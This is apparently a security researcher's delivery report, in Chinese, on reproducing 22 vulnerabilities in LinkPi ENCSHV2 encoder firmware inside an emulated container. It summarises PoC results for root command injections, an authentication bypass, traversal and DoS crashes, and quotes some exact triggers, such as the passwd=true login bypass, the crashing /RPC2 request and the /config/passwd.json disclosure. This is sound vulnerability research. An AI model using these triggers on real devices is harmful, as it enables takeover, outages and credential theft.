# LinkPi ENCSHV2 20260930 漏洞复现交付

LinkPi ENCSHV2（HiSilicon SS524V100，ARM32）固件 build 20260930 的漏洞迁移核验与复现交付。
20 条 VULN-* 由 ENC1 20260930 的 21 条逐条迁移核验（同平台对照 ENCS1 20260930），均 PASS；另含非 ENC1 迁移条目
2 条：`VULN-jsonrpc-null-deref-netmanager-dos`（本轮新挖掘）、`VULN-relay-devmode-nginxconf-rce`。CVE-2026-155911 / CVE-2026-155912 按用户要求本轮不复现。

- 固件：`rootfs-encshv2-20260930.zip`（234,676,738 字节，sha256 `417dc7bd33329b286f9dbe321ab4fd2f00f7cdc314366fded3a9987a3275039e`）
  - `rootfs.ext4`（Android sparse v1.0，chunks=4038）sha256 `2ba575538594c33686076551ee87b848a8d874222cd9540398de2701bc20c23e`
  - sparse→raw（`tools/sparse_to_raw.py`）后 raw ext4 sha256 `306f3fb6d5998380bfdc7c00b838c66b51d7d534947c349e9b775af9762d9d44`
  - `debugfs -R "rdump / extracted/rootfs"` 解包（e2fsprogs 1.47.4）
- 镜像：`linkpi-encshv2:20260930`（`FROM scratch`，厂商 rootfs 原样 + `qemu-arm-static` + arm64 busybox 入口）
  - digest `sha256:004f78aafe395803dc7f1a26a973f927f7bf488f590a992f78c6bea884413cf8`
  - `docker run -itdP <image>` 只发布 80/tcp；nginx/1.22.1 + nginx-http-flv-module 1.2.4、PHP/8.0.28（php-fpm `-R`）、BusyBox v1.31.1
  - `verify-image.sh` 实测 `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）
- ENCSHV2 与 ENC1/ENCS1 的关系：`/link/webflex`、`/link/shell`、`/link/bin/*`、`/usr/nginx`、`/usr/php`、`bin/busybox`
  与 ENCS1 20260930 **逐字节一致**（`diff -rq`）；全树差异只在 `/link/config*`（`board.json`/`board_fpga.json`/
  `hardware.json`/`hardware_fpga.json`/`config.json`/`group.json`/`fac` 及新增 `config_fpga.json`、
  `config_fpga_bak.json`、`.board.json.swp`，ENCS1 的 `/link/config/led/` 不在本固件）与
  `/link/script/developer/.git/{index,logs/HEAD}`。因此 20 条迁移条目的核验结果与 ENCS1 一致：
  **20 PASS**（BusyBox 1.31.1 的 tar 拒绝 symlink 成员）。
- 平台差异（详见各报告 §2/§3）：`fac=ENCSHV2`、`hardware.interfaceV=[HDMI, SDI]`、`capability.vo2.chip=gs2972`、
  `gpio.name=gpio4_2 / gpio.mux=bspmm 0x170F0008 0x1200 / gpio.index=34`（ENCS1 为 gpio12_5 /
  `bspmm 0x10FF0114 0x1001` / 101）；`board.json` 的 SDI 默认走 `Link` 芯片（FPGA 板本 `board_fpga.json` 仍为 fpga i2c 0x6a）；
  新增 `config_fpga.json`/`config_fpga_bak.json`/`.board.json.swp`。
- 动态验证：每条由 `repro-verify.sh` 真实跑 PoC + `dumpcap` 抓包（iface `lo0`）+ nonce 绑定；
  共 22 条：PASS=22、UNVERIFIED=0。

## 新漏洞挖掘（hunt）记录

针对 ENCSHV2 平台差异（SS524V100、SDI+HDMI、busybox 1.31.1、daemon 集合）做了一次针对性的
≥7.0 挖掘，结论：**新增 1 条** `VULN-jsonrpc-null-deref-netmanager-dos`（PASS，CVSS 7.5，未认证 DoS），
其余差异未发现独立于既有 20 条之外的新 ≥7.0 问题。

- 新增发现 `VULN-jsonrpc-null-deref-netmanager-dos`（PASS）：
  nginx `/RPC2` 反代 `127.0.0.1:6002` 的 `/link/bin/NetManager` 使用与 Monitor 同一个
  `libLinkBase.so.1.0.0` `JsonRPCServer::call`（ARM32 0x2e054，未登记 object 名 → 0x2e260 空指针解引用 SIGSEGV）。
  `NetManager` 由 `init.sh` 无条件启动、`app.sh` `default_programs` 常驻拉起，未认证一条
  `POST /RPC2 {"method":"rpcz_<hex>.no_such_method"}` 即 502（daemon 崩溃）。同一 lib 也被
  Encoder/PortCtrl/mqtt/PTZ/OLED/Logger 依赖，本轮只实测 NetManager。真机上 `app.sh` 每 3 秒重启
  被杀进程 → 单次为约 3 秒的 RPC 不可用窗口，持续 DoS 需反复发请求。详见其报告。
  （ENC1/ENCS1 交付只收录了 Monitor /RPC6 的同根因条目 `VULN-jsonrpc-null-deref-dos`；
  ENC4 交付在 aarch64 上也发现了 NetManager 同根因，本轮在 ENCSHV2 上独立实测确认。）
- 已检视面与结论：
  - `/link/webflex/**/*.php` 全部 `exec`/`shell_exec`/`file_put_contents` 汇点：均落在既有 20 条的某个族里
    （`relay.php` 未认证派发 `Ctx` 任意方法 + 任意文件写、`monitor.php` 未认证 `Link\Api` 派发、4 个上传端点、
    nginx `/config` alias）；`link/upgrade.php` 的 `wget` 拼串即 CVE-2026-155912（按用户要求不复现）；
    `link/timer/healConf.php` 由 cron 本地调用，无网络触发入口。
  - nginx 配置（`nginx.conf`/`web.conf`/`rtmp.conf`/`.htaccess`）：`/RPC`..`/RPC9` 反代（6001/6002/6003/6004/
    7010/7020/7030/7040/7050）里的 `/RPC2`（NetManager）本轮新实测（见上）；其余 RPC 后端在容器内需手工拉起、
    未逐个实测。`/config/`、`/files/`、`/res/`、`/timezone/`、`/usb/`、`/.htaccess` alias 已由
    `VULN-nginx-config-alias-disclosure` 覆盖。
  - daemon 集合：`service.json`（telnet/ssh/php/nginx/crond/onvif/ndi/sls 全 true）；`init.sh` 里
    `/link/bin/Logger &`、`/link/bin/NetManager &`、`app.sh start &`、`gpio.sh &`；`telnetd`/`sshd` 只在设备侧监听、
    镜像契约只发布 80/tcp，不在本轮可复现面内。
  - 脚本可控数据源：`hardware.json` gpio.mux（`VULN-gpiosh-eval-hardware-cmd-injection`）、`config.json` onvif suffix /
    rtmp.conf（`VULN-relay-rtmpconf-execpull-rce` / `VULN-appsh-onvif-gw-cmd-injection`）、rtty.json
    （`VULN-appsh-rtty-config-cmd-injection`）、cron 字段（`VULN-relay-systemcrontab-cmd-injection`）均已由既有条目覆盖。
  - ENCSHV2 独有文件：`config_fpga.json`/`config_fpga_bak.json`（与 `config.json` 同构的编码配置，经 `/config/` alias
    未认证可读 → 已并入 `VULN-nginx-config-alias-disclosure` 的同类披露面；其中 `"passwd"` 字段为流/RTSP 密码）；
    `/link/config/.board.json.swp`（vim swap，含构建机路径/用户名，信息量低，不单列条目）。
  - developer 模式（`/link/script/developer`、:1080 nginx_dev.conf）出厂 `developer.json` `enable=false`，
    service.sh 只在 enable=true 时启动该 nginx → 不在默认攻击面内，未纳入。
- 边界：只在 80/tcp 发布面做动态验证；要把 `/RPC`（Encoder）、`/RPC3..`、telnetd/sshd 或 developer 模式纳入
  范围需先扩镜像暴露端口或改配置。

## 宿主机限制（如实记录）

- macOS（Darwin / bash 3.2）：`preflight.sh` 的 `os` 与 `bash >= 4.4` 两项必然 FAIL，其余项
  （docker/dumpcap/tshark/capinfos/python3/config）通过；构建目录内放了 GNU `timeout` shim 供 capture 脚本调用。
- 真实设备内核/驱动/视频采集未启动，仅用户态 Web 栈；容器内未还原 uid/gid；未启动的 vendor daemon 在各条报告
  §4 用 `docker exec` 按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。
- 扩展复现（NVD 候选）：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`。

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| VULN-appsh-onvif-gw-cmd-injection | PASS | 318 | evidence/VULN-appsh-onvif-gw-cmd-injection.pcap | poc/VULN-appsh-onvif-gw-cmd-injection.py | REPORT-VULN-appsh-onvif-gw-cmd-injection.md | GET /config/onv_c208b132.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| VULN-appsh-rtty-config-cmd-injection | PASS | 230 | evidence/VULN-appsh-rtty-config-cmd-injection.pcap | poc/VULN-appsh-rtty-config-cmd-injection.py | REPORT-VULN-appsh-rtty-config-cmd-injection.md | GET /config/rtty_b2520aad.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| VULN-default-admin-creds | PASS | 106 | evidence/VULN-default-admin-creds.pcap | poc/VULN-default-admin-creds.py | REPORT-VULN-default-admin-creds.md | admin/admin session -> /dashboard.php 200, /sys.php 200 |
| VULN-flvlive-null-deref-dos | PASS | 98 | evidence/VULN-flvlive-null-deref-dos.pcap | poc/VULN-flvlive-null-deref-dos.py | REPORT-VULN-flvlive-null-deref-dos.md | nginx-http-flv-module flv_live NULL-deref worker crash via GET /flv?port=1935&app=live HTTP/1.0 without Host; no-Host /flv trigger -> 0 bytes (eof=True); held keeper connection dropped (eof); dashboard 302 after trigger (worker respawned); repeat trigger identical (2nd keeper dropped) |
| VULN-flvlive-stream-leak-dos | PASS | 6024 | evidence/VULN-flvlive-stream-leak-dos.pcap | poc/VULN-flvlive-stream-leak-dos.py | REPORT-VULN-flvlive-stream-leak-dos.md | nginx-http-flv-module 1.2.4 /flv leaks one ngx_rtmp_live_stream_t per unique stream name (facb13cd fix absent): unique 200 -> <stream> 1->201; unique 200 -> <stream> 201->401; worker RSS 20408->20528 kB (+120 kB for 400 unique names) |
| VULN-gpiosh-eval-hardware-cmd-injection | PASS | 122 | evidence/VULN-gpiosh-eval-hardware-cmd-injection.pcap | poc/VULN-gpiosh-eval-hardware-cmd-injection.py | REPORT-VULN-gpiosh-eval-hardware-cmd-injection.md | GET /config/gpio_d388ea2d.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| VULN-jsonrpc-null-deref-dos | PASS | 66 | evidence/VULN-jsonrpc-null-deref-dos.pcap | poc/VULN-jsonrpc-null-deref-dos.py | REPORT-VULN-jsonrpc-null-deref-dos.md | baseline /RPC6 remote.getState -> HTTP 200; POST /RPC6 rpcz_5c49eabe.no_such_method -> HTTP 502; recheck /RPC6 remote.getState -> HTTP 502; /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| VULN-lph-login-typejuggling-auth-bypass | PASS | 120 | evidence/VULN-lph-login-typejuggling-auth-bypass.pcap | poc/VULN-lph-login-typejuggling-auth-bypass.py | REPORT-VULN-lph-login-typejuggling-auth-bypass.md | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n    "data": {\n        "enable": false,\n        "server": "ntp1.aliyun.com",\n  '; GET /config/LPHAUTH_RV_393867d11f1cc2d6c9be57e0_260a4960.txt -> 'LPHAUTH_RV_393867d11f1cc2d6c9be57e0_260a4960 uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| VULN-monitor-api-auth-bypass-rce | PASS | 90 | evidence/VULN-monitor-api-auth-bypass-rce.pcap | poc/VULN-monitor-api-auth-bypass-rce.py | REPORT-VULN-monitor-api-auth-bypass-rce.md | GET /config/rce.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| VULN-netmanager-rpc-cmd-injection | PASS | 384 | evidence/VULN-netmanager-rpc-cmd-injection.pcap | poc/VULN-netmanager-rpc-cmd-injection.py | REPORT-VULN-netmanager-rpc-cmd-injection.md | GET /config/nm_525f3ec5.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| VULN-nginx-config-alias-disclosure | PASS | 164 | evidence/VULN-nginx-config-alias-disclosure.pcap | poc/VULN-nginx-config-alias-disclosure.py | REPORT-VULN-nginx-config-alias-disclosure.md | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 38916 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| VULN-relay-ctx-cmdinj-multi | PASS | 86 | evidence/VULN-relay-ctx-cmdinj-multi.pcap | poc/VULN-relay-ctx-cmdinj-multi.py | REPORT-VULN-relay-ctx-cmdinj-multi.md | GET /config/net_32e2c1cf.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| VULN-relay-renamestorage-oldname-traversal | PASS | 102 | evidence/VULN-relay-renamestorage-oldname-traversal.pcap | poc/VULN-relay-renamestorage-oldname-traversal.py | REPORT-VULN-relay-renamestorage-oldname-traversal.md | GET /files/rn_7f28ed30.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| VULN-relay-rtmpconf-execpull-rce | PASS | 110 | evidence/VULN-relay-rtmpconf-execpull-rce.pcap | poc/VULN-relay-rtmpconf-execpull-rce.py | REPORT-VULN-relay-rtmpconf-execpull-rce.md | GET /config/rtmp_1cb560af.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| VULN-relay-saveconfigfile-filewrite-rce | PASS | 88 | evidence/VULN-relay-saveconfigfile-filewrite-rce.pcap | poc/VULN-relay-saveconfigfile-filewrite-rce.py | REPORT-VULN-relay-saveconfigfile-filewrite-rce.md | GET /fwprobe_816006f7.php?c=id -> 'FWPROBE_RV-237bab872138ec307643a81e_816006f7\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_816006f7.txt -> 'FWPROBE_RV-237bab872138ec307643a81e_8160' |
| VULN-relay-systemcrontab-cmd-injection | PASS | 86 | evidence/VULN-relay-systemcrontab-cmd-injection.pcap | poc/VULN-relay-systemcrontab-cmd-injection.py | REPORT-VULN-relay-systemcrontab-cmd-injection.md | GET /config/cron_a643e3aa.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| VULN-relay-updaterecordfilesname-traversal-rce | PASS | 102 | evidence/VULN-relay-updaterecordfilesname-traversal-rce.pcap | poc/VULN-relay-updaterecordfilesname-traversal-rce.py | REPORT-VULN-relay-updaterecordfilesname-traversal-rce.md | GET /upr_057d0b56/x.php?c=id -> 'UPREN_RV_fd236dfdd92f3aff34babd21_057d0b56\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)'; client 192.168.65.1 |
| VULN-update-unsigned-tar-runonce-rce | PASS | 152 | evidence/VULN-update-unsigned-tar-runonce-rce.pcap | poc/VULN-update-unsigned-tar-runonce-rce.py | REPORT-VULN-update-unsigned-tar-runonce-rce.md | GET /config/upd_0b207e9c.txt -> 'uid=0(root) gid=0(root) groups=0(root)\nnonce=RV-8b1a41955780'; container-side source 192.168.65.1 |
| VULN-uploadconf-tzselect-rce | PASS | 76 | evidence/VULN-uploadconf-tzselect-rce.pcap | poc/VULN-uploadconf-tzselect-rce.py | REPORT-VULN-uploadconf-tzselect-rce.md | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| VULN-uploadres-traversal-rce | PASS | 50 | evidence/VULN-uploadres-traversal-rce.pcap | poc/VULN-uploadres-traversal-rce.py | REPORT-VULN-uploadres-traversal-rce.md | GET /lp_uploadres_probe.php -> 'VULNPROBE uid=0(root) gid=0(root) groups=0(root)\n REMOTE=192.168.65.1'; REMOTE_ADDR=192.168.65.1 |
| VULN-jsonrpc-null-deref-netmanager-dos | PASS | 80 | evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap | poc/VULN-jsonrpc-null-deref-netmanager-dos.py | REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_9907ff94.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| VULN-relay-devmode-nginxconf-rce | PASS | 172 | evidence/VULN-relay-devmode-nginxconf-rce.pcap | poc/VULN-relay-devmode-nginxconf-rce.py | REPORT-VULN-relay-devmode-nginxconf-rce.md | GET /hook_29241962.php -> 'DEVMODE_RV-6b2c66b5e22b628e8071e9e3\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)' |

总计 22 条：PASS=22 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
